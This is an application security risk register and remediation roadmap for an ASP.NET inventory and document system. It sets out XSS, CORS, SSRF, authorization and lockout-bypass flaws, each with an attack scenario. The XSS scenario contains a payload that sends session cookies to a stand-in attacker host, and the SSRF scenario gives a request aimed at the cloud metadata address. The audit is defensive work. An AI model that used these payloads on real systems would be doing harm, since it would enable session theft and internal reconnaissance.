# ⚠️ Remaining Risks Register & Production Security Roadmap
**Project:** SMS-Website (Sparepart Management System & IM Digital)  
**Lead Auditor:** Senior Application Security Engineer  
**Date:** 26 November 2026  
**Status:** **ACTIVE RISKS REGISTER (Pre-Batch 2 Remediation)**  

---

## 1. Executive Risk Overview

While **Batch 1** successfully neutralized all confirmed **Critical** vulnerabilities (remote unauthenticated deletion and signature forgery), the application remains vulnerable to multiple **High** and **Medium** severity threats.

Deploying the application to production in its current state introduces severe risks to:
1. **Corporate Infrastructure:** Unrestricted access to Office 365 SMTP accounts.
2. **Financial & Supply Chain Operations:** Unauthorized adjustments to physical spare part counts and inventory balances.
3. **User & Session Integrity:** Cross-site scripting (XSS) and cross-origin credential reflection (CORS).
4. **Internal Network Security:** Server-Side Request Forgery (SSRF) and internal port scanning.

---

## 2. Detailed Threat Models for Active Vulnerabilities

### 2.1 SMS-VULN-003: Stored Cross-Site Scripting (XSS) in Dashboard
* **Severity:** **HIGH** (CVSS: 8.2)
* **Affected Component:** `Pages/ImDigital/Dashboard.cshtml` lines 161, 164, 222, 228, 231
* **Attack Scenario:**
  1. An operator with document creation access creates or modifies an IM document.
  2. The attacker injects a malicious payload in the `Description` or `AlasanRevisi` field:
     `'); fetch('https://attacker.com/steal?cookie=' + document.cookie); //`
  3. When an administrator or plant manager visits `/im-digital/dashboard`, the unencoded `@Html.Raw(...)` directive inside the `onclick` handler executes the script in the victim's authenticated session.
* **Potential Business Impact:**
  - Administrative session takeover.
  - Client-side DOM manipulation.
  - Silently triggering state-changing requests using the victim's elevated credentials.

---

### 2.2 SMS-VULN-004: Plaintext Corporate SMTP Password Storage & View Exposure
* **Severity:** **HIGH** (CVSS: 7.7)
* **Affected Component:** `Controllers/EmailSettingsController.cs` lines 83–100; `Views/EmailSettings/Index.cshtml` line 131
* **Attack Scenario:**
  1. Any employee with basic login access (e.g., maintenance operator, warehouse staff) logs in.
  2. The employee navigates directly to `http://<target>/EmailSettings`.
  3. Because `EmailSettingsController.Index()` does not verify `CanEmailSettings` permission, the view loads successfully.
  4. The employee right-clicks and inspects the HTML source code, reading the plaintext corporate Office 365 password directly from `<input type="password" value="[EXPOSED_PASSWORD]" ... />`.
* **Potential Business Impact:**
  - Complete takeover of corporate email accounts (`smtp.office365.com`).
  - Business Email Compromise (BEC), spear-phishing from trusted corporate domains.
  - Corporate IP blacklisting and severe reputation loss.

---

### 2.3 SMS-VULN-005: Permissive CORS with Credential Reflection
* **Severity:** **HIGH** (CVSS: 7.5)
* **Affected Component:** `Program.cs` lines 224–231, 351
* **Attack Scenario:**
  1. An authenticated employee visits an external website (e.g., phishing link, forum, compromised third-party site).
  2. The malicious website issues cross-origin AJAX requests to `http://sms-internal/api/im/active` with `withCredentials = true`.
  3. Due to `policy.SetIsOriginAllowed(_ => true).AllowCredentials()`, the server responds with `Access-Control-Allow-Origin: https://evil.com` and `Access-Control-Allow-Credentials: true`.
  4. The attacker's script reads sensitive manufacturing documentation, division data, and pending tasks.
* **Potential Business Impact:**
  - Massive data exfiltration of internal manufacturing and formulation records.
  - Violation of trade secret protections and confidentiality agreements.

---

### 2.4 SMS-VULN-006: Broken Function-Level Authorization on Inventory Mutations
* **Severity:** **HIGH** (CVSS: 8.5)
* **Affected Component:** `Controllers/BarangMasukController.cs` line 141; `Controllers/BarangKeluarController.cs` line 146; `Controllers/MasterDataController.cs` line 216
* **Attack Scenario:**
  1. An employee without inventory management privileges (denied access to UI buttons) issues direct HTTP POST requests to `/BarangMasuk/SubmitBatch` or `/BarangKeluar/SubmitBatch`.
  2. The server executes `_inventoryService.CreateBarangMasukBatchAsync` without verifying `CanBarangMasuk` or `CanBarangKeluar`.
* **Potential Business Impact:**
  - Disruption of physical warehouse inventory records.
  - Falsification of stock counts, masking theft or loss of expensive industrial spare parts.
  - Audit failures during annual financial and physical inventory reconciliation.

---

### 2.5 SMS-VULN-009: SSRF & Internal Port Scanning via TestSmtpConnection
* **Severity:** **HIGH** (CVSS: 7.6)
* **Affected Component:** `Controllers/EmailSettingsController.cs` lines 176–205
* **Attack Scenario:**
  1. An authenticated attacker issues a POST request to `/EmailSettings/TestSmtpConnection` with parameters `server=169.254.169.254&port=80` or targeting internal Docker container IPs (`172.17.0.x`).
  2. The server establishes an outbound TCP socket connection and returns error messages revealing whether the port is open, listening, or closed.
* **Potential Business Impact:**
  - Internal network reconnaissance and mapping of private cloud topology.
  - Potential exploitation of internal unauthenticated microservices or cloud metadata services.

---

### 2.6 SMS-VULN-007: Rate Limiting & Lockout Bypass via X-Forwarded-For
* **Severity:** **MEDIUM** (CVSS: 5.3)
* **Affected Component:** `Program.cs` lines 314–316; `Controllers/AccountController.cs` line 56
* **Attack Scenario:** An attacker conducts automated brute-force attacks against user passwords, incrementing or randomizing the `X-Forwarded-For` header with each attempt. The server treats each request as originating from a new IP address, rendering the 15-attempt lockout ineffective.

---

### 2.7 SMS-VULN-008: Unconditional Developer Exception Page in Production
* **Severity:** **MEDIUM** (CVSS: 4.3)
* **Affected Component:** `Program.cs` line 333
* **Attack Scenario:** Triggering a 500 internal server error causes ASP.NET Core to display the interactive developer exception page, exposing file system paths, framework versions, database queries, and stack traces.

---

## 3. Operational & Regulatory Compliance Impact

| Compliance / Operational Domain | Affected Regulation / Standard | Non-Compliance Risk |
|---|---|---|
| **Good Manufacturing Practice (GMP / BPOM)** | Annex 11 (Computerized Systems) & 21 CFR Part 11 | Digital records and inventory mutations lack strict non-repudiation and access control guarantees. |
| **Information Security (ISO/IEC 27001:2022)** | Controls A.8.24 (Cryptography), A.8.2 (Privileged Access) | Plaintext credentials in database and view models violate basic cryptographic controls. |
| **Personal Data Protection (UU PDP No. 27/2022)** | Articles 35, 36 (Technical Security Measures) | Exposure of user sessions and sensitive operational data to cross-origin exfiltration. |

---

## 4. Prioritized Implementation Roadmap

```
                          REMEDIATION ROADMAP
┌────────────────────────────────────────────────────────────────────────┐
│ BATCH 1: CRITICAL CORE SECURITY (COMPLETED & VERIFIED)                 │
│ • SMS-VULN-001: ImController RBAC & Parameter Spoofing                 │
│ • SMS-VULN-002: Digital Signature Authorization & PBKDF2 Password Hash  │
└───────────────────────────────────┬────────────────────────────────────┘
                                    │
                                    ▼
┌────────────────────────────────────────────────────────────────────────┐
│ BATCH 2: HIGH SEVERITY APPLICATION HARDENING (IMMEDIATE PRIORITY)      │
│ • SMS-VULN-003: Sanitize Dashboard.cshtml (Replace Html.Raw with data) │
│ • SMS-VULN-004: Encrypt SMTP Passwords & Mask in View Models           │
│ • SMS-VULN-005: Restrict CORS Policy to Explicit Allowed Origins       │
│ • SMS-VULN-006: Add RbacHelper Permission Checks to Inventory POSTs    │
│ • SMS-VULN-009: Protect TestSmtpConnection with CSRF, RBAC & IP Filter │
└───────────────────────────────────┬────────────────────────────────────┘
                                    │
                                    ▼
┌────────────────────────────────────────────────────────────────────────┐
│ BATCH 3: DEFENSIVE & ENVIRONMENT HARDENING                             │
│ • SMS-VULN-007: Configure KnownProxies for Kestrel ForwardedHeaders    │
│ • SMS-VULN-008: Wrap UseDeveloperExceptionPage in IsDevelopment()      │
│ • NV-001 / NV-002: Verify Dewacloud TLS & Database Firewall ACLs       │
└────────────────────────────────────────────────────────────────────────┘
```

---

## 5. Production Go/No-Go Decision Gate

To reach **Production Ready** status, the following mandatory conditions must be satisfied:
1. ✅ **Batch 1:** Critical vulnerabilities resolved (*Completed*).
2. ⏳ **Batch 2:** All 5 High-Severity vulnerabilities resolved (*Awaiting User Approval*).
3. ⏳ **Batch 3:** Medium-Severity hardening and developer exception pages secured.
4. ⏳ **Infrastructure Pre-Flight:** Confirm HTTPS redirection and database isolation on Dewacloud.

**RECOMMENDATION:** Proceed immediately with **Batch 2** implementation.
